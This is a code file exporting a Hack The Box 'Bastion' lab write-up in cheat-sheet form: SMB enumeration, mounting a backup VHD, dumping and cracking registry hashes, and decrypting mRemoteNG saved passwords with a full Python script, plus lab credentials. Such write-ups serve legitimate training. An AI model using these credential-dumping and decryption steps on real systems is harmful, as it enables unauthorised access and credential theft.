export const BASTION_WRITEUP = String.raw`# HTB: Bastion (OSCP Cheat Sheet)

*Easy | Windows | SMB → VHD mount → registry dump → SSH → mRemoteNG privesc*

[Hack The Box: Bastion](https://app.hackthebox.com/machines/Bastion)

## Machine Info

| Field | Value |
| --- | --- |
| OS | Windows Server 2016 |
| IP | 10.10.10.134 |
| Initial foothold | SMB share → mounted VHD → SAM/SYSTEM dump |
| Privesc | mRemoteNG saved credentials (confCons.xml) |

## Port / Service Table

| Port | Service | Use |
| --- | --- | --- |
| 22 | SSH | OpenSSH for Windows: login as recovered users |
| 135 | MSRPC | Windows RPC |
| 139 | NetBIOS | File/printer sharing |
| 445 | SMB | Backups share (READ/WRITE as guest) |

## Recon

` + '```bash' + `
nmap -sT -p- --min-rate 10000 -oA scans/nmap-alltcp 10.10.10.134
nmap -sC -sV -p 22,135,139,445 -oA scans/nmap-tcpscripts 10.10.10.134
` + '```' + `

## Enumeration: SMB

` + '```bash' + `
smbmap -H 10.10.10.134 -u df
smbclient -N -L //10.10.10.134
` + '```' + `

- Guest access to ` + '`Backups`' + ` share (READ, WRITE)
- ` + '`note.txt`' + ` warns against copying the full backup locally (too slow over VPN) → mount instead

## Mount the Share

` + '```bash' + `
mount -t cifs //10.10.10.134/backups /mnt -o user=,password=
find /mnt/ -type f
` + '```' + `

- Share contains a ` + '`WindowsImageBackup`' + ` with two ` + '`.vhd`' + ` files

## Mount the VHD

` + '```bash' + `
apt install libguestfs-tools
guestmount --add '/mnt/.../9b9cfbc4-369e-11e9-a17c-806e6f6e6963.vhd' --inspector --ro /mnt2/
` + '```' + `

- First VHD fails ("no operating system was found"); second mounts the full Windows filesystem

## Dump Hashes from Registry

` + '```bash' + `
cd /mnt2/Windows/System32/config
secretsdump.py -sam SAM -security SECURITY -system SYSTEM LOCAL
` + '```' + `

- Also reveals an LSA ` + '`DefaultPassword`' + ` secret: ` + '`bureaulampje`' + `

## Crack Hash

- Submit NTLM hash to [crackstation.net](https://crackstation.net/) → recovers ` + '`l4mpje`' + `'s password (matches the LSA default password above)

## Shell as l4mpje (SSH)

` + '```bash' + `
ssh L4mpje@10.10.10.134
# password: bureaulampje
type user.txt
` + '```' + `

## Privesc Enumeration

` + '```powershell' + `
dir 'C:\Program Files (x86)'
` + '```' + `

- ` + '`mRemoteNG`' + ` installed → check ` + '`AppData\Roaming\mRemoteNG\confCons.xml`' + ` for saved, AES-GCM-encrypted connection passwords (two nodes: ` + '`DC`' + ` as Administrator, ` + '`L4mpje-PC`' + ` as L4mpje)

## Decrypt mRemoteNG Passwords

Three options (pick one):

**1. Within mRemoteNG (GUI):** Drop ` + '`confCons.xml`' + ` into a local mRemoteNG install → Tools → External Tools → add a tool running ` + '`cmd /c echo %username% %password%`' + ` → right-click connection → External Tools → run it to pop the decrypted creds.

**2. mremoteng-decrypt (Java)**

` + '```bash' + `
java -jar decipher_mremoteng.jar <encrypted_password_string>
` + '```' + `

**3. Script it (Python, AES-GCM, default key ` + '`mR3m`' + `)**

` + '```python' + `
#!/usr/bin/env python3
import base64, hashlib, re, sys
from Cryptodome.Cipher import AES

with open(sys.argv[1], 'r') as f:
    conf = f.read()

nodes = re.findall('<Node .+/>', conf)
for node in nodes:
    user = re.findall(' Username="(\\w*)"', node)[0]
    enc = base64.b64decode(re.findall(' Password="([^ ]+)"', node)[0])
    salt, nonce, cipher, tag = enc[:16], enc[16:32], enc[32:-16], enc[-16:]
    key = hashlib.pbkdf2_hmac("sha1", b"mR3m", salt, 1000, dklen=32)
    aes = AES.new(key, AES.MODE_GCM, nonce=nonce)
    aes.update(salt)
    password = aes.decrypt_and_verify(cipher, tag).decode()
    print(f"Username:{user}\nPassword:{password}\n")
` + '```' + `

` + '```bash' + `
./mRemoteNG-decrypt.py confCons.xml
# Administrator: thXLHM96BeKL0ER2
# L4mpje: bureaulampje
` + '```' + `

## Shell as Administrator (SSH)

` + '```bash' + `
ssh administrator@10.10.10.134
# password: thXLHM96BeKL0ER2
type root.txt
` + '```' + `

## Key Takeaways / OSCP Notes

- **Always mount, don't copy** large share content (` + '`mount -t cifs`' + `) when a note warns about transfer size. Saves time and avoids triggering slow transfers.
- **VHD/VHDX backups on SMB shares** are a classic HTB/real-world pattern. Mount with ` + '`guestmount`' + ` to get filesystem + registry access without needing the box to be live.
- **Offline SAM/SYSTEM/SECURITY dumps**: ` + '`secretsdump.py -sam SAM -security SECURITY -system SYSTEM LOCAL`' + ` works equally well against files pulled from a mounted disk.
- **LSA secrets** (` + '`DefaultPassword`' + `, cached autologon creds) are worth checking as they are often reused elsewhere.
- **mRemoteNG ` + '`confCons.xml`' + `** is a recurring privesc target: AES-GCM encrypted, PBKDF2-HMAC-SHA1 key derived from a static default password (` + '`mR3m`' + `, 1000 iterations) unless the user set a custom master password.
- **SSH on Windows (OpenSSH for Windows)** behaves like a normal *nix shell, so don't assume you need ` + '`evil-winrm`' + ` or PSRemoting if port 22 is open.
`;
